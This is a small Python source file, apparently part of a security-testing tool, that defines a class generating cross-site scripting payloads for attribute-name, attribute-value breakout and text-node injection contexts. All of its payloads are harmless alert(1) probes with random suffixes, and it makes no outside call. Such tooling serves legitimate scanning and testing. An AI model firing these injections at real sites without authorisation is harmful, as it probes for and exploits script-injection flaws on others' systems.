import uuid
import base64

class PayloadGenerator:
    """
    Generates XSS payloads for different injection contexts.
    """
    def __init__(self, randomize=True):
        self.randomize = randomize
        self.base_payload = "<script>alert(1)</script>"
    
    def _random_suffix(self):
        # add random string to avoid caching
        return base64.urlsafe_b64encode(uuid.uuid4().bytes)[:6].decode()
    
    def _apply_random(self, payload):
        if self.randomize:
            return payload + self._random_suffix()
        return payload
    
    def attribute_name(self):
        # for injection into attribute names like <div onerror=...>
        return self._apply_random("onerror=alert(1)")
    
    def attribute_value(self):
        # break out of attribute value context
        return self._apply_random('"><script>alert(1)</script>')
    
    def text_node(self):
        # basic script injection
        return self._apply_random(self.base_payload)
